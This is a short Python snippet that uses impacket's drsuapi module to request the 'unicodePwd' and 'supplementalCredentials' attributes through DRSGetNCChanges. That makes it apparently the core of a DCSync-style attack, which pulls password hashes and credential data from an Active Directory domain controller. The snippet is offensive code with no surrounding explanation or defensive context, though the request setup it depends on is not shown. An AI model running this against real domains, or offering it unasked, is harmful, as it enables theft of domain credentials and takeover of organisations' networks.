from impacket.dcerpc.v5 import drsuapi

def replicate_credentials(client, request):
    request['attributes'] = ['unicodePwd', 'supplementalCredentials']
    return drsuapi.DRSGetNCChanges(client, request)
